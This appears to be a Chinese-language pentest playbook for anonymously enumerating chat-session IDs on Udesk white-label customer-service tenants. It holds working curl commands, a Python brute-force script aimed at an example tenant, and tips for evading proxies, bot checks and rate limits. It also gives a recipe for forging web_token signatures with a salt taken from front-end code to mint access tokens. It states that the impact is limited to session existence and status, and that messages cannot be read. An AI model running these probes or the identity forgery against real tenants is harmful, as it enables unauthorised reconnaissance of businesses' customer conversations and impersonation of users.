# Udesk 白标租户 `/cs/im/client/im_sub_sessions/{id}` 零鉴权会话存在性/状态枚举

## 1. 适用面与前置条件

- 目标站内嵌 Udesk 客服，域名形如 `<tenant>.s9.udeskglobal.com`（区服可能是 s4/s8/s9 等，先从主站页面/JS 里找实际域名，不要硬编码 s9）。
- 无需任何账号、Cookie、Authorization 或签名——**完全匿名**。
- 只需知道/猜到一个 `im_sub_session_id`；该 ID 是**全局递增且稀疏**的整数，可小范围顺序枚举。
- 直连目标域；若本机有系统代理/TUN，先 `curl --noproxy '*'`，避免白标域被代理层 TLS EOF/502 制造假阴性。

## 2. 指纹

主站前端 chunk 里通常能搜到：

```
udeskglobal.com          # 客服域名
web_plugin_id            # 数字，标识该租户插件
signature / nonce / timestamp / web_token
```

主站页面里也可能直接出现 `*.s9.udeskglobal.com` 的 script/iframe。

## 3. 核心判据（两条命令定生死）

存在且在线：

```bash
curl -sS --noproxy '*' \
  "https://<tenant>.s9.udeskglobal.com/cs/im/client/im_sub_sessions/598825"
# HTTP 200 {"code":1000,"status":"open"}
```

不存在：

```bash
curl -sS --noproxy '*' \
  "https://<tenant>.s9.udeskglobal.com/cs/im/client/im_sub_sessions/598826"
# HTTP 200 {"msg":"会话不存在","code":1001}
```

- `code=1000` + `status`（open/…） → 会话存在，且能读到开闭状态。
- `code=1001` + `msg="会话不存在"` → 该 ID 无会话。
- 两者响应体稳定可区分 → 构成**存在性 oracle**，可批量判定租户内哪些会话在线。

## 4. 鉴权缺失的阴性/阳性对照

带一个完全伪造的 token，回显应与不带 token 完全一致：

```bash
curl -sS --noproxy '*' \
  "https://<tenant>.s9.udeskglobal.com/cs/im/client/im_sub_sessions/598825?access_token=00000000-0000-0000-0000-000000000000"
# HTTP 200 {"code":1000,"status":"open"}  ← 与无 token 相同，接口不校验令牌
```

## 5. 批量枚举（python3 + requests，直连）

```python
import requests, time

BASE = "https://<tenant>.s9.udeskglobal.com"   # 例：tebbit.s9.udeskglobal.com
s = requests.Session()
s.trust_env = False            # 直连；如需平台代理则去掉并设置 proxies
s.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"})

hits = []
for sid in range(598800, 598850):          # 从已知 ID 附近开始；全局递增，稀疏
    try:
        r = s.get(f"{BASE}/cs/im/client/im_sub_sessions/{sid}", timeout=10)
        j = r.json()
    except Exception as e:
        print(sid, "ERR", e); continue
    if j.get("code") == 1000:
        hits.append((sid, j.get("status")))
        print("HIT", sid, j)
    elif j.get("code") != 1001:
        print("UNEXPECTED", sid, r.status_code, r.text[:200])
    time.sleep(1.0)                        # 保守限速，避免触发风控
print("alive:", hits)
```

判读：`HIT` 即存在的子会话。仅凭本接口**只能**拿到“存在/不存在 + 开闭状态”，拿不到消息、工单、附件内容。

## 6. 边界（不要误报成读消息）

同一租户 IM 读接口的鉴权是 `access_token` + `user_id` 强配对：

- `access_token=<A 的 token>` 配 `user_id=<B 的 uid>` 打 `/cs/im/client/im/pre_sessions/msg` → `{"code":9007,"缺失或无效 access_token"}`。
- 用 A 的 token + A 的 uid，但把 `im_sub_session_id` / `customer_im_session_id` 换成 B 的 → 仍只返回 A 自己的 `im_log`。
- 因此本条的危害面严格限定为：**未授权的会话存在性与状态枚举**（low），不要升级为“可读他人聊天记录”。

## 7. 顺带可测的攻击面（同租户）

- 身份伪造：从前端 chunk 取共享盐，`signature = SHA1("nonce=&timestamp=&web_token=&<盐>").upper()`，POST `/cs/im/client/im_user` 可用自签 `web_token` 换取 `access_token`（服务端按 web_token get-or-create）。可用来测越权，但读消息受上述配对校验拦截。
- 工单插件：GET `/spa1/im/web_ticket_plugin`，`4001` 表示 Web 工单插件未开启。

## 8. 失败常见原因

| 现象 | 原因/处理 |
|---|---|
| 连接被重置 / TLS EOF / 502 / 空响应 | 走了系统代理或 CDN 中间层，改 `--noproxy '*'` / `trust_env=False` |
| 全部 `code=1001` | ID 猜偏了：该租户 ID 段稀疏，扩大范围；或域名区服（s4/s9）选错 |
| 403 / 人机页 | 白标租户网关按 UA/Referer 拦，补浏览器 UA；必要时带 `Origin: https://<主站域>` |
| 429 / 频繁失败 | 请求太快，降到 ≥1s/req |
| 返回内容不是 JSON | 命中了其它客服产品/静态页，先确认 `udeskglobal.com` 与 `web_plugin_id` 指纹 |